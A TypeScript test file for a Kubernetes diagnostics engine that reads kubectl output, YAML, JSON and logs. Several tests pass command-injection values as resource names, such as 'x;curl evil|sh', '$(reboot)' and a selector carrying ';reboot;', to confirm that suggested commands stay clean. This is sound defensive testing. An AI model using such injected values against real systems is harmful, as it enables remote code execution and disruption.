import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyze, Masker, parse, renderText } from '../src/engine/index.ts';
import { cases } from './cases.ts';
import { EVENTS_113, EVENTS_NEW, POD_JSON, POD_YAML } from './fixtures.ts';
import { crashed, describeClaim, describeCronJob, describeIngress, describeJob, describePod, describeService, normal, ready, warn } from './helpers.ts';

const ids = (t: string) => analyze(t).findings.map((f) => f.rule);
const kinds = (t: string) => analyze(t).detected.map((d) => d.kind);

test('YAML: reads two containers with different problems and quotes folded lines', () => {
  const r = analyze(POD_YAML);
  const oom = r.findings.find((f) => f.rule === 'oom-killed')!;
  assert.equal(oom.container, 'worker');
  assert.match(oom.explanation, /256Mi/);
  assert.deepEqual(oom.evidence.map((e) => e.text.trim()), ['memory: 256Mi', 'terminated:', 'exitCode: 137', 'reason: OOMKilled']);
  const image = r.findings.find((f) => f.rule === 'image-not-found')!;
  assert.equal(image.container, 'sidecar');
  assert.equal(image.evidence.filter((e) => /rpc error|failed to resolve|: not found'/.test(e.text)).length, 3);
});

test('JSON: pretty printed, on one line, and inside a List', () => {
  assert.deepEqual(ids(POD_JSON), ['unschedulable-resources']);
  assert.deepEqual(ids(JSON.stringify(JSON.parse(POD_JSON))), ['unschedulable-resources']);
  const list = JSON.stringify({ apiVersion: 'v1', items: [JSON.parse(POD_JSON)], kind: 'List' }, null, 4);
  assert.deepEqual(ids(list), ['unschedulable-resources']);
});

test('JSON log lines are logs, not Kubernetes objects', () => {
  assert.deepEqual(kinds('{"level":"error","msg":"boom"}\n{"level":"info","msg":"bye"}'), ['logs']);
});

test('YAML of a kind that is not read is skipped and named', () => {
  const r = analyze('apiVersion: networking.k8s.io/v1\nkind: NetworkPolicy\nmetadata:\n  name: api\nspec:\n  podSelector: {}\n');
  assert.equal(r.findings.length, 0);
  assert.match(r.detected[0].note!, /skipped NetworkPolicy/);
  assert.ok(r.askFor.length);
});

test('a healthy Deployment as YAML is read, and gives no finding and no note', () => {
  const r = analyze('apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: api\nspec:\n  replicas: 1\nstatus:\n  conditions:\n  - reason: MinimumReplicasAvailable\n    status: "True"\n    type: Available\n');
  assert.equal(r.findings.length, 0);
  assert.equal(r.detected[0].note, undefined);
});

test('a Job, CronJob or Deployment gets a finding of its own, with its name and namespace and no pod', () => {
  const job = analyze(describeJob({ failed: 7, events: [warn('BackoffLimitExceeded', 'Job has reached the specified backoff limit', 'job-controller')] }));
  assert.deepEqual([job.findings[0].object, job.findings[0].namespace, job.findings[0].pod], ['job/nightly-report-28391040', 'shop', undefined]);
  assert.match(job.detected[0].note!, /a Job/);
  assert.equal(job.pods.length, 0);
  const json = analyze(JSON.stringify({ apiVersion: 'batch/v1', kind: 'Job', metadata: { name: 'load-1', namespace: 'jobs' }, spec: { backoffLimit: 2 }, status: { conditions: [{ type: 'Failed', status: 'True', reason: 'BackoffLimitExceeded', message: 'Job has reached the specified backoff limit' }] } }, null, 2));
  assert.deepEqual([json.findings[0].rule, json.findings[0].object, json.findings[0].namespace], ['job-backoff-limit', 'job/load-1', 'jobs']);
  assert.match(json.findings[0].explanation, /backoff limit 2/);
});

test('two Jobs in one paste each get their own finding, and a pod next to them keeps its own', () => {
  const gaveUp = warn('BackoffLimitExceeded', 'Job has reached the specified backoff limit', 'job-controller');
  const r = analyze([describeJob({ name: 'load-1', events: [gaveUp] }), describeJob({ name: 'load-2', events: [gaveUp] }), describePod({ name: 'load-2-x7k2p', owner: 'Job/load-2', containers: [crashed(137, 'OOMKilled')] })].join('\n'));
  assert.deepEqual(r.findings.map((f) => [f.rule, f.object ?? f.pod]), [['oom-killed', 'load-2-x7k2p'], ['job-backoff-limit', 'job/load-1'], ['job-backoff-limit', 'job/load-2']]);
});

test('a ReplicaFailure condition on a Deployment is read, so the quota rule can answer', () => {
  const r = analyze('apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: api\n  namespace: shop\nstatus:\n  conditions:\n  - message: \'pods "api-6d5f9c7b8-4kz8n" is forbidden: exceeded quota: team, requested: requests.cpu=1, used: requests.cpu=4, limited: requests.cpu=4\'\n    reason: FailedCreate\n    status: "True"\n    type: ReplicaFailure\n');
  assert.deepEqual(r.findings.map((f) => f.rule), ['quota-exceeded']);
});

test('names in commands for a Job are checked like pod names', () => {
  const r = analyze(describeJob({ name: 'x;curl${IFS}evil', events: [warn('BackoffLimitExceeded', 'Job has reached the specified backoff limit', 'job-controller')] }));
  assert.ok(r.findings[0].next.every((c) => !c.run.includes('curl')));
  assert.match(r.findings[0].next[0].run, /job-name=<job>/);
});

test('events as YAML objects', () => {
  const t = `apiVersion: v1\nkind: Event\ninvolvedObject:\n  fieldPath: spec.containers{app}\n  kind: Pod\n  name: api-1\nmessage: 'Error: secret "db-login" not found'\nmetadata:\n  name: api-1.17\nreason: Failed\ntype: Warning\n`;
  const f = analyze(t).findings[0];
  assert.deepEqual([f.rule, f.pod, f.container], ['secret-missing', 'api-1', 'app']);
});

test('events table of kubectl 1.13 and older', () => {
  const f = analyze(EVENTS_113).findings;
  assert.deepEqual(f.map((x) => [x.rule, x.pod]), [['readiness-failed', 'cart-0']]);
  assert.match(f[0].explanation, /404/);
});

test('events table with a namespace column and repeat counts, split by pod', () => {
  const f = analyze(EVENTS_NEW).findings;
  assert.deepEqual(f.map((x) => [x.rule, x.pod]).sort(), [['crash-loop-no-detail', 'cart-0'], ['unschedulable-taint', 'search-1']]);
  assert.match(f.find((x) => x.pod === 'search-1')!.explanation, /Repair the node/);
});

test('events table whose column spacing was lost', () => {
  const t = 'LAST SEEN TYPE REASON OBJECT MESSAGE\n9s Warning FailedScheduling pod/search-1 0/4 nodes are available: 4 Insufficient cpu.';
  assert.deepEqual(ids(t), ['unschedulable-resources']);
});

test('describe with single spaces between columns', () => {
  assert.deepEqual(ids('Events:\n  Type Reason Age From Message\n  Warning Failed 12s (x3 over 40s) kubelet Error: configmap "app" not found'), ['configmap-missing']);
});

test('old and new kubectl layouts give the same answer', () => {
  for (const kubectl of ['old', 'new'] as const) {
    const r = analyze(describePod({ kubectl, containers: [crashed(137, 'OOMKilled', { limit: '64Mi' })] }));
    assert.deepEqual(r.findings.map((f) => f.rule), ['oom-killed']);
    assert.deepEqual(r.pods[0].name, 'api-6d5f9c7b8-m2xkq');
  }
});

test('several outputs in one paste, with prompts and fences', () => {
  const t = [
    '$ kubectl get pods -n shop', 'NAME                  READY   STATUS             RESTARTS   AGE', 'api-6d5f9c7b8-m2xkq   0/1     CrashLoopBackOff   5          7m', '',
    'me@laptop ~ % kubectl describe pod api-6d5f9c7b8-m2xkq -n shop', describePod({ containers: [crashed(1)], events: [warn('BackOff', 'Back-off restarting failed container app in pod api')] }),
    '```', '$ kubectl logs api-6d5f9c7b8-m2xkq --previous', 'starting', 'Error: connect ECONNREFUSED 10.96.12.4:5432', '```',
  ].join('\n');
  const r = analyze(t);
  assert.deepEqual(r.detected.map((d) => d.kind), ['pod table', 'describe', 'logs']);
  assert.deepEqual(r.pods.length, 1);
  assert.deepEqual(r.findings.map((f) => f.rule), ['dependency-unreachable', 'exit-1']);
});

test('separate files are joined, and evidence names the file', () => {
  const r = analyze([{ name: 'd.txt', text: describePod({ containers: [crashed(1)] }) }, { name: 'l.txt', text: 'ok\nEACCES: permission denied' }]);
  const f = r.findings.find((x) => x.rule === 'permission-denied-in-log')!;
  assert.deepEqual(f.evidence.map((e) => [e.source, e.line]).at(-1), ['l.txt', 2]);
});

test('probe output with line breaks stays inside the events', () => {
  const t = describePod({ containers: [{}], events: [warn('Unhealthy', 'Readiness probe failed: checking'), 'line two: connection refused', normal('Pulled', 'Container image already present')] });
  const r = analyze(t);
  assert.deepEqual(r.detected.map((d) => d.kind), ['describe']);
  assert.match(r.findings[0].explanation, /connection was refused/);
});

test('a termination message over several lines does not hide the exit code', () => {
  const t = describePod({ containers: [crashed(1, 'Error', { last: { is: 'Terminated', reason: 'Error', message: 'Traceback:\nValueError: bad port\n  at main', code: 1 } })] });
  assert.deepEqual(ids(t), ['exit-1']);
});

test('two pods are kept apart', () => {
  const t = `${describePod({ name: 'a-1', containers: [crashed(127)] })}\n\n${describePod({ name: 'b-1', containers: [ready] })}`;
  const r = analyze(t);
  assert.deepEqual(r.findings.map((f) => [f.rule, f.pod]), [['exit-127', 'a-1']]);
  assert.deepEqual(r.pods.map((p) => p.healthyNow), [false, true]);
});

test('Windows line ends and terminal colours', () => {
  const t = describePod({ containers: [crashed(127)] }).replace('Error', '\u001b[31mError\u001b[0m').replace(/\n/g, '\r\n');
  assert.deepEqual(ids(t), ['exit-127']);
});

test('no match: says so and asks for more', () => {
  const r = analyze('hello world');
  assert.equal(r.findings.length, 0);
  assert.deepEqual(r.askFor.map((c) => c.run.split(' ').slice(0, 3).join(' ')), ['kubectl describe pod', 'kubectl get pod', 'kubectl get events']);
  assert.equal(analyze('').findings.length, 0);
});

test('a healthy pod with an old crash is marked as an earlier problem', () => {
  const r = analyze(describePod({ containers: [{ ...ready, last: { is: 'Terminated', reason: 'OOMKilled', code: 137 }, restarts: 1 }] }));
  assert.equal(r.findings[0].rule, 'oom-killed');
  assert.match(r.notes.join(' '), /running and ready now/);
});

test('names from the paste cannot inject into suggested commands', () => {
  const t = describePod({ name: 'x;curl evil|sh', containers: [crashed(1)] }) + '\nError: configmap "$(reboot)" not found';
  for (const f of analyze(t).findings) for (const c of [...f.next.map((n) => n.run), ...f.fixes.map((x) => x.body)]) assert.doesNotMatch(c, /evil|reboot/);
});

test('broken or hostile input does not throw or hang', () => {
  const big = `${'a '.repeat(40)}\n`.repeat(20000);
  const start = Date.now();
  for (const t of [POD_YAML.slice(0, 700), POD_JSON.slice(0, 300), 'apiVersion: v1\nkind: Pod\nmetadata: [', 'kind: Pod\nmetadata:\n  a: &a [*a, *a]\n', '{\n"apiVersion": 1', big, `Normal ${' x'.repeat(20000)}`, `${' '.repeat(50000)}x`, `Warning  A${'1 '.repeat(20000)}`, 'a-'.repeat(30000), `image: ${'a.'.repeat(20000)}`]) {
    assert.doesNotThrow(() => analyze(t));
  }
  assert.ok(Date.now() - start < 5000, `took ${Date.now() - start} ms`);
  assert.ok(parse([{ name: 'x', text: big }]).lines.length > 1000);
});

test('kubectl logs -c in the paste ties the log to that container', () => {
  const t = `${describePod({ containers: [crashed(1), { ...ready, name: 'proxy' }] })}\n$ kubectl logs api -c proxy\nError: upstream reset`;
  const f = analyze(t).findings[0];
  assert.equal(f.rule, 'exit-1');
  assert.ok(!f.evidence.some((e) => /upstream/.test(e.text)));
});

test('masking and parsing stay fast on long odd lines', () => {
  const start = Date.now();
  for (const t of ['a-'.repeat(50000), 'a.'.repeat(50000), `image: ${'a-a.'.repeat(25000)}`, 'password'.repeat(8000), `kubectl ${'-n '.repeat(60)}zz`, `kubectl ${'-n x '.repeat(60)}zz`]) {
    analyze(t);
    new Masker(t).mask(t);
  }
  assert.ok(Date.now() - start < 3000, `took ${Date.now() - start} ms`);
});

test('the log, Job and rollout patterns stay fast on hostile input', () => {
  const texts = [`Exception in thread "${'a'.repeat(300_000)}`, 'Caused by: '.repeat(30_000), `Traceback (most recent call last)\n${'aaaa.'.repeat(60_000)}\n`, `Uncaught ${'E'.repeat(300_000)}`,
    'panic: '.repeat(60_000), `Waiting for deployment "${'x'.repeat(300_000)}`, `Name: a\nNamespace: b\nStrategyType: x\nConditions:\n${'  Available '.repeat(60_000)}`, `${describePod({ containers: [crashed(1)] })}\n${'Error: Cannot find module \''.repeat(20_000)}`];
  const start = Date.now();
  for (const t of texts) analyze(t);
  assert.ok(Date.now() - start < 3000, `took ${Date.now() - start} ms`);
});

const TWO = (kind: string, a: string, b: string) => `NAMESPACE   LAST SEEN   TYPE      REASON         OBJECT              MESSAGE
shop        2m          Warning   Failed         ${`${kind}/${a}`.padEnd(19)} Error creating: pods "x" is forbidden: exceeded quota: team, requested: cpu=1
jobs        2m          Warning   Failed         ${`${kind}/${b}`.padEnd(19)} Error creating: pods "y" is forbidden: exceeded quota: batch, requested: cpu=1`;

test('two objects with the same problem each get an answer that names them', () => {
  assert.deepEqual(analyze(TWO('replicaset', 'api-1', 'load-1')).findings.map((f) => [f.rule, f.object, f.namespace, f.pod]),
    [['quota-exceeded', 'replicaset/api-1', 'shop', undefined], ['quota-exceeded', 'replicaset/load-1', 'jobs', undefined]]);
});

test('objects and pods with the same name in two namespaces are kept apart', () => {
  assert.deepEqual(analyze(TWO('replicaset', 'api-1', 'api-1')).findings.map((f) => f.namespace), ['shop', 'jobs']);
  const r = analyze(TWO('pod', 'web-0', 'web-0'));
  assert.deepEqual(r.pods.map((p) => [p.name, p.namespace, p.findings]), [['web-0', 'shop', 1], ['web-0', 'jobs', 1]]);
  assert.match(renderText(r, undefined, { summaryOnly: true }), /shop\/web-0 [\s\S]*jobs\/web-0 /);
});

const pair = [describePod({ name: 'a-1', containers: [crashed(1)] }), describePod({ name: 'b-1', containers: [crashed(1)] })].join('\n');
for (const [name, command] of Object.entries({ plain: 'kubectl logs b-1 -n shop --previous', 'flags first': '$ kubectl -n shop logs --tail 50 -c app b-1', 'pod/ form': 'kubectl logs pod/b-1 app --namespace=shop | tail -5' })) {
  test(`a log goes to the pod its kubectl line names, also among several pods: ${name}`, () => {
    const f = analyze(`${pair}\n${command}\nModuleNotFoundError: No module named 'x'`).findings.filter((x) => x.rule === 'log-code-missing');
    assert.deepEqual(f.map((x) => [x.pod, x.container]), [['b-1', 'app']]);
  });
}

test('a log of a pod that was not pasted is not blamed on another pod', () => {
  const r = analyze(`${describePod({ name: 'a-1', containers: [crashed(1)] })}\nkubectl logs c-9 -n shop\nModuleNotFoundError: No module named 'x'`);
  assert.equal(r.findings.find((f) => f.rule === 'log-code-missing')!.pod, 'c-9');
});

test('a log of a deployment or a selector names no pod, so the only failing pod gets it', () => {
  for (const c of ['kubectl logs deployment/a -n shop', 'kubectl logs -l app=a -n shop']) {
    assert.equal(analyze(`${describePod({ name: 'a-1', containers: [crashed(1)] })}\n${c}\nModuleNotFoundError: No module named 'x'`).findings.find((f) => f.rule === 'log-code-missing')!.pod, 'a-1', c);
  }
});

test('the settings of a CronJob are not searched as if they were events', () => {
  const r = analyze(describeCronJob({ schedule: '0/5 nodes are available: 5 Insufficient cpu' }));
  assert.deepEqual(r.findings, []);
});

test('thousands of events for different objects stay fast', () => {
  const rows = Array.from({ length: 20_000 }, (_, i) => `shop        2m          Warning   BackOff        pod/web-${i}   Back-off restarting failed container`);
  const start = process.cpuUsage(); // Processor time, so that a busy machine does not matter.
  assert.equal(analyze(`NAMESPACE   LAST SEEN   TYPE      REASON         OBJECT      MESSAGE\n${rows.join('\n')}`).pods.length, 20_000);
  const took = process.cpuUsage(start).user / 1000;
  assert.ok(took < 8000, `took ${took} ms`);
});

test('an events row that is wider than its header keeps its full name and namespace', () => {
  const head = 'NAMESPACE   LAST SEEN   TYPE      REASON   OBJECT      MESSAGE';
  const row = (pod: string) => `shop        2m          Warning   Failed   pod/${pod}   Error: secret "db" not found`;
  assert.deepEqual(analyze([head, row('web-0'), row('web-0-longer-1'), row('web-0-longer-2')].join('\n')).pods.map((p) => [p.namespace, p.name]), [['shop', 'web-0'], ['shop', 'web-0-longer-1'], ['shop', 'web-0-longer-2']]);
});

test('a name the server does not know and a server that is silent get different answers', () => {
  const ask = (line: string) => analyze(`${describePod({ containers: [crashed(1)] })}\n${line}`).findings.find((f) => f.rule === 'dependency-unreachable')!;
  assert.match(ask('Error: getaddrinfo ENOTFOUND orders-db').explanation, /does not exist/);
  assert.match(ask('Error: getaddrinfo EAI_AGAIN orders-db').explanation, /gave no answer/);
  assert.match(ask('Error: getaddrinfo EAI_AGAIN orders-db').next.map((n) => n.run).join(), /kube-dns/);
  assert.match(ask('Error: connect ECONNREFUSED 10.96.12.4:5432').title, /could not reach/);
});

test('tables of other objects are read row by row, with their namespace', () => {
  const r = analyze('NAMESPACE   NAME   TYPE           CLUSTER-IP   EXTERNAL-IP   PORT(S)        AGE\nshop        web    LoadBalancer   10.96.12.4   <pending>     80:31544/TCP   14m\nstaging     web    LoadBalancer   10.96.12.9   <pending>     80:31545/TCP   15m\n');
  assert.deepEqual(r.findings.map((f) => [f.namespace, f.object, f.pod]), [['shop', 'service/web', undefined], ['staging', 'service/web', undefined]]);
  assert.equal(r.detected[0].kind, 'object table');
});

test('an Ingress with several lines of labels before its namespace is still seen as one object', () => {
  const r = analyze(describeIngress('web:80 (<error: services "web" not found>)'));
  assert.deepEqual(r.detected.map((d) => d.kind), ['describe']);
  assert.equal(r.findings[0].object, 'ingress/web');
  assert.equal(r.findings[0].namespace, 'shop');
});

test('a pasted selector or name cannot put a command into the suggested commands', () => {
  const r = analyze(describeService({ endpoints: '', selector: "app=web';reboot;'" }));
  assert.ok(r.findings.length);
  assert.ok(!JSON.stringify([r.findings[0].next, r.findings[0].fixes]).includes('reboot'));
});

test('the four ways a volume claim can wait are told apart', () => {
  const ask = (reason: string, message: string) => analyze(describeClaim({ events: [warn(reason, message)] })).findings[0];
  assert.match(ask('ProvisioningFailed', 'storageclass.storage.k8s.io "fast" not found').title, /does not exist/);
  assert.match(ask('ProvisioningFailed', 'rpc error: code = ResourceExhausted desc = volume limit reached').title, /could not make/);
  assert.match(ask('FailedBinding', 'no persistent volumes available for this claim and no storage class is set').title, /no storage class/);
  const waits = ask('WaitForFirstConsumer', 'waiting for first consumer to be created before binding');
  assert.match(waits.title, /waits for a pod/);
  assert.equal(waits.role, 'clue');
});

test('a Windows version that does not fit gets one answer, not two', () => {
  const ids = analyze(cases['windows-version-mismatch'].match.pull).findings.map((f) => f.rule);
  assert.deepEqual(ids, ['windows-version-mismatch']);
});
